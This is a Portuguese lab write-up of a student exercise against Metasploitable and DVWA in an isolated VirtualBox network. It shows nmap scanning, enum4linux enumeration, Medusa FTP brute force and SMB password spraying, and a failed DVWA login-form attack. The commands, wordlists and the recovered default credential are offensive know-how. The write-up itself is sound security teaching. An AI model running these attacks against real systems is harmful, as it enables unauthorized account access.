# Simulação de Ataque de Força Bruta com Medusa e Nmap

> **Aviso ético:** Todos os testes descritos neste repositório foram realizados exclusivamente em ambiente de laboratório local e isolado (Oracle VirtualBox em rede *Host-Only*), com máquinas intencionalmente vulneráveis, apenas para fins educacionais. 

## Objetivo

Este projeto documenta uma atividade prática inspirada em um desafio da DIO, simulando ataques de **força bruta**, **enumeração de usuários** e ***password spraying*** com **Nmap** e **Medusa** no **Kali Linux**, tendo o **Metasploitable ** (e o **DVWA**) como ambiente alvo.

O propósito foi entender na prática como serviços mal configurados e credenciais fracas facilitam acessos não autorizados e como mitigar esses riscos.

---

## 1. Ambiente e Reconhecimento

- **Atacante:** Kali Linux (Oracle VirtualBox — adaptador *Host-Only*)
- **Alvo:** Metasploitable  / DVWA (Oracle VirtualBox — adaptador *Host-Only*)

Primeiro, conferi o IP da interface de rede, testei a conectividade com o alvo via `ping` e mapeei as portas e versões de serviços com o `nmap`:

```bash
ifconfig
```

```bash
ping -c 3 192.168.56.104
```

![Verificação de conectividade com Ping](Imagens/VERIFICACAO_DO_PING_MS.PNG)

Em seguida, executei o Nmap especificando as portas de interesse (`-p`) e a detecção de versões (`-sV`):

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.104
```

![Verificação de portas abertas e versões com Nmap](Imagens/VERIFICACAO_DE_PORTAS_NMAP.PNG)

---

## 2. Criação das Wordlists

Para os testes, criei pequenas *wordlists* de usuários e senhas em arquivos `.txt`:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

---


### 3. Força bruta em FTP

Utilizei o Medusa com as *wordlists* criadas para testar credenciais no serviço FTP:


Após identificar a credencial válida, validei o acesso conectando diretamente ao serviço FTP e listando os arquivos do diretório:

```bash
ftp 192.168.56.104
```

![Validação de acesso no serviço FTP](Imagens/FTP.PNG)

---

### 3.1. Enumeração de usuários e *Password Spraying* em *SMB*

Primeiro, utilizei o `enum4linux` para automatizar a coleta de informações do alvo, listando usuários e compartilhamentos disponíveis:

```bash
enum4linux -a 192.168.56.104 | tee enum4_output.txt

less enum4_output.txt
```

![Coleta de informações e enumeração SMB com enum4linux](Imagens/COLETA_DE_INFORMACOES_MS.PNG)

![Listagem de usuários e compartilhamentos com enum4linux](Imagens/COLETA_DE_INFORMACOES_MS2.PNG)

Com os usuários mapeados, apliquei o método de ***password spraying*** com o Medusa no módulo `smbnt`. Essa abordagem testa poucas senhas comuns contra vários usuários, sendo útil para reduzir o risco de bloqueio de conta por excesso de tentativas em um único usuário:

```bash
medusa -h 192.168.56.104 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Por fim, validei a credencial encontrada (`msfadmin:msfadmin`) listando os compartilhamentos disponíveis com o `smbclient`:

```bash
smbclient -L //192.168.56.104 -U msfadmin
```

![Password spraying no SMB com Medusa e validação com smbclient](Imagens/TESTE_DE_USERS_E_SENHAS.PNG)

---

### 3.2. Registro de limitação observada no formulário web (DVWA)

Durante a atividade, um dos comandos apresentados na aula para atacar o formulário de login do DVWA não funcionou conforme esperado:

```bash
medusa -h 192.168.56.104 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

**Análise técnica do erro:**

 Busquei entender o motivo da falha e encontrei os seguintes pontos:
- O módulo `-M http` do Medusa é voltado para autenticação HTTP básica, não reconhecendo parâmetros de formulários HTML (`PAGE`, `FORM`, `FAIL`), o que gera avisos de método inválido (`Invalid method`) ou falsos positivos.
- Ao tentar adaptar para o módulo `-M web-form`, a página `/dvwa/login.php` responde com redirecionamento HTTP `302`, que o `web-form` não processa nesse fluxo. Para automatizar esse teste com o Medusa, seria necessário mirar diretamente no módulo interno de *Brute Force* do DVWA (`/dvwa/vulnerabilities/brute/`) enviando o cookie de sessão autenticado (`PHPSESSID` e `security=low`) via `CUSTOM-HEADER`.

Mesmo com a falha na automação (que gerou falsos positivos no terminal à direita), validei o acesso manual ao DVWA (192.168.56.104/dvwa/login.php), como mostra o navegador à esquerda:

![Registro da limitação DVWA](Imagens/LOGIN_DVWA.PNG)

---

## 4. Conclusão
Com este exercício, aprendi e refleti bastante sobre a importância da segurança da informação na prática. Adotar senhas fortes, longas e únicas trocando-as imediatamente em caso de suspeita ou confirmação de comprometimento; e ativar a autenticação multifator sempre que possível dificulta muito o trabalho de quem tenta invadir um sistema.
